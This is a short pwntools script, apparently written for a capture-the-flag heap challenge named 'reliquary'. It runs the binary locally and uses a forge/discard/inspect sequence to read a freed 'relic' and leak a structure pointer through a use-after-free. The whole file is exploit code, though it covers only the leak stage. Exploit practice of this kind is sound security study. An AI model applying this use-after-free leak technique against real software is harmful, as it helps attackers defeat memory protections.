from pwn import *
import sys
context.log_level='debug'
context.arch='amd64'

BIN='/home/thinh/ctf/bypassctf/scratch/92/testenv/reliquary'
LD='/home/thinh/ctf/bypassctf/scratch/92/testenv/ld-linux-x86-64.so.2'
LIBDIR='/home/thinh/ctf/bypassctf/scratch/92/testenv'

def start():
    return process([LD,'--library-path',LIBDIR,BIN])

p=start()
menu=b'[1]forge [2]inspect [3]reforge [4]discard [5]leave\n> '
p.recvuntil(menu)

# 1. forge relic 0 len 48
p.send(b'1\n')
p.recvuntil(b'length (max 48): ')
p.send(b'48\n')
p.recvuntil(b'relic bytes: ')
p.send(b'A'*48)
p.recvuntil(b'forged relic #0\n')
p.recvuntil(b'> ')

# 2. discard 0
p.send(b'4\n')
p.recvuntil(b'which: ')
p.send(b'0\n')
p.recvuntil(b'discarded\n')
p.recvuntil(b'> ')

# 3. forge relic 1 len 48, send 1 byte only
p.send(b'1\n')
p.recvuntil(b'length (max 48): ')
p.send(b'48\n')
p.recvuntil(b'relic bytes: ')
p.send(b'B')
p.recvuntil(b'forged relic #1\n')
p.recvuntil(b'> ')

# 4. inspect relic 0 stale -> should leak D0 struct
p.send(b'2\n')
p.recvuntil(b'which: ')
p.send(b'0\n')
data=p.recvuntil(b'\n', drop=True)
print('LEAK HEX:', data.hex())
print('LEAK:', data)
if len(data)>=0x18:
    s0=u64(data[0x10:0x18])
    print('S0 leak =', hex(s0))
p.close()
